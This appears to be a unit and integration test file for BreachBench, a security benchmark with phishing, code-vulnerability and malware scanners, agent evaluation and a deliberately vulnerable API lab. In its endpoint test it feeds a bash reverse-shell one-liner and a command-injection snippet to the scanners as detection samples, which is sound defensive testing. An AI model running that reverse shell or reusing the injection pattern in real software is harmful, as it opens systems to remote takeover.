"""
Comprehensive Unit & Integration Test Suite for BreachBench.
Run via:
  python3 -m unittest discover -s tests -v
  pytest -q
"""
from __future__ import annotations

import json
import os
import tempfile
import unittest
from pathlib import Path

from fastapi.testclient import TestClient

from app.main import app as breachbench_app
from breachbench.agent_eval import evaluate_agent
from breachbench.cli import main as cli_main
from breachbench.code_scanner import evaluate_code_corpus, scan_code_path, scan_code_snippet
from breachbench.engine import (
    analyze_api_surface,
    evaluate_trapni_posture,
    load_phishing_eval_data,
    score_phishing_email,
    walk_scenario,
)
from breachbench.malware_scanner import (
    evaluate_malware_corpus,
    scan_malware_payload,
    scan_malware_target,
)
from breachbench.multi_machine import deploy_machines
from labs.vulnerable_api.app import app as lab_app

ROOT_DIR = Path(__file__).resolve().parent.parent


class TestBreachBenchSuite(unittest.TestCase):
    def setUp(self) -> None:
        os.environ["TRAPNI_THREAT_CANARY"] = "UNITTEST_CANARY_9911_DO_NOT_LEAK"
        self.bb_client = TestClient(breachbench_app)
        self.lab_client = TestClient(lab_app)

    def test_01_phishing_and_prompt_injection_corpus(self) -> None:
        rows = load_phishing_eval_data()
        self.assertEqual(len(rows), 30)
        for row in rows:
            res = score_phishing_email(
                subject=row["subject"],
                body=row["body"],
                from_name=row.get("from_name", ""),
                from_address=row.get("from_address", ""),
                reply_to=row.get("reply_to", ""),
                auth_results=row.get("auth_results", []),
                attachments=row.get("attachments", []),
            )
            if (row.get("gold_label") or row.get("label")) in ("phishing", "suspicious"):
                self.assertIn(res["verdict"], ("danger", "caution"), f"Missed phishing: {row['id']}")
            else:
                self.assertEqual(res["verdict"], "clear", f"False positive on benign: {row['id']}")
            self.assertNotIn("UNITTEST_CANARY_9911_DO_NOT_LEAK", json.dumps(res))

    def test_02_code_vulnerability_scanner_and_corpus(self) -> None:
        metrics = evaluate_code_corpus()
        self.assertEqual(metrics["total_snippets"], 12)
        self.assertEqual(metrics["precision"], 1.0)
        self.assertEqual(metrics["recall"], 1.0)
        self.assertEqual(metrics["false_positive_rate"], 0.0)
        self.assertEqual(metrics["cwe_identification_accuracy"], 1.0)

        vuln_sample = scan_code_path(ROOT_DIR / "samples" / "code" / "vulnerable_service.py")
        self.assertEqual(vuln_sample["verdict"], "danger")
        self.assertGreaterEqual(vuln_sample["total_findings"], 4)

        safe_sample = scan_code_path(ROOT_DIR / "samples" / "code" / "safe_service.py")
        self.assertEqual(safe_sample["verdict"], "clear")
        self.assertEqual(safe_sample["total_findings"], 0)

    def test_03_malware_and_supply_chain_scanner_and_corpus(self) -> None:
        metrics = evaluate_malware_corpus()
        self.assertEqual(metrics["total_artifacts"], 12)
        self.assertEqual(metrics["precision"], 1.0)
        self.assertEqual(metrics["recall"], 1.0)
        self.assertEqual(metrics["false_positive_rate"], 0.0)
        self.assertEqual(metrics["category_accuracy"], 1.0)

        bad_pkg = scan_malware_target(str(ROOT_DIR / "samples" / "malware" / "suspicious_package.json"))
        self.assertTrue(bad_pkg["malicious"])
        self.assertIn("supply_chain_hook", bad_pkg["categories_detected"])

        good_pkg = scan_malware_target(str(ROOT_DIR / "samples" / "malware" / "benign_package.json"))
        self.assertFalse(good_pkg["malicious"])
        self.assertEqual(good_pkg["verdict"], "clear")

    def test_04_agent_evaluation_suite_and_openai_guard(self) -> None:
        rep = evaluate_agent(provider="deterministic")
        self.assertEqual(rep["total_tasks"], 15)
        self.assertEqual(rep["passed_tasks"], 15)
        self.assertEqual(rep["overall_pass_rate"], 1.0)
        for sname, svals in rep["suites"].items():
            self.assertEqual(svals["pass_rate"], 1.0, f"Suite failed: {sname}")

        # Verify OpenAI provider requires OPENAI_API_KEY when none is set
        old_key = os.environ.pop("OPENAI_API_KEY", None)
        try:
            with self.assertRaises(ValueError):
                evaluate_agent(provider="openai", api_key="")
        finally:
            if old_key is not None:
                os.environ["OPENAI_API_KEY"] = old_key

    def test_05_multi_machine_permission_gate_and_audit_log(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            audit_path = Path(tmpdir) / "audit.jsonl"

            # 1. Without permission confirmation -> blocked
            blocked = deploy_machines(
                confirm_permission=False,
                interactive=False,
                audit_log_path=audit_path,
            )
            self.assertEqual(blocked["status"], "blocked_missing_permission")
            self.assertFalse(blocked["authorized"])
            self.assertTrue(audit_path.exists())

            # 2. With explicit permission confirmation -> dry-run only on authorized hosts
            permitted = deploy_machines(
                confirm_permission=True,
                execute_ssh=False,
                interactive=False,
                audit_log_path=audit_path,
            )
            self.assertEqual(permitted["status"], "completed")
            self.assertTrue(permitted["authorized"])
            self.assertEqual(permitted["authorized_hosts_count"], 2)
            self.assertEqual(permitted["skipped_unauthorized_count"], 1)

    def test_06_cli_subcommands(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            out_json = Path(tmpdir) / "bench.json"
            out_md = Path(tmpdir) / "bench.md"
            self.assertEqual(cli_main(["benchmark", "--out", str(out_json), "--md", str(out_md)]), 0)
            self.assertTrue(out_json.exists())
            self.assertTrue(out_md.exists())

            self.assertEqual(cli_main(["scan-code", str(ROOT_DIR / "samples" / "code" / "safe_service.py"), "--json"]), 0)
            self.assertEqual(cli_main(["scan-malware", str(ROOT_DIR / "samples" / "malware" / "benign_package.json"), "--json"]), 0)
            self.assertEqual(cli_main(["eval-agent", "--provider", "deterministic", "--json"]), 0)
            self.assertEqual(cli_main(["deploy-machines", "--no-interactive"]), 2)
            self.assertEqual(cli_main(["deploy-machines", "--confirm-permission", "--no-interactive"]), 0)

    def test_07_fastapi_endpoints_and_owasp_lab(self) -> None:
        r = self.bb_client.get("/v1/health")
        self.assertEqual(r.status_code, 200)
        self.assertIn("code_vulnerability_scanner_cwe_owasp", r.json()["capabilities"])

        r_code = self.bb_client.post(
            "/v1/code/scan",
            json={"code": "import os\nos.system('ping ' + user_host)", "filename": "ping.py"},
        )
        self.assertEqual(r_code.status_code, 200)
        self.assertIn("CWE-78", r_code.json()["cwes_detected"])

        r_mal = self.bb_client.post(
            "/v1/malware/scan",
            json={"content": "bash -i >& /dev/tcp/198.51.100.44/4444 0>&1", "filename": "shell.sh"},
        )
        self.assertEqual(r_mal.status_code, 200)
        self.assertTrue(r_mal.json()["malicious"])

        # OWASP Lab BOLA check
        r_vuln = self.lab_client.get("/vuln/notes/note-admin-1")
        self.assertEqual(r_vuln.status_code, 200)
        r_safe_denied = self.lab_client.get("/safe/notes/note-admin-1", headers={"X-Account-Id": "acct-member"})
        self.assertIn(r_safe_denied.status_code, (403, 404))


if __name__ == "__main__":
    unittest.main()
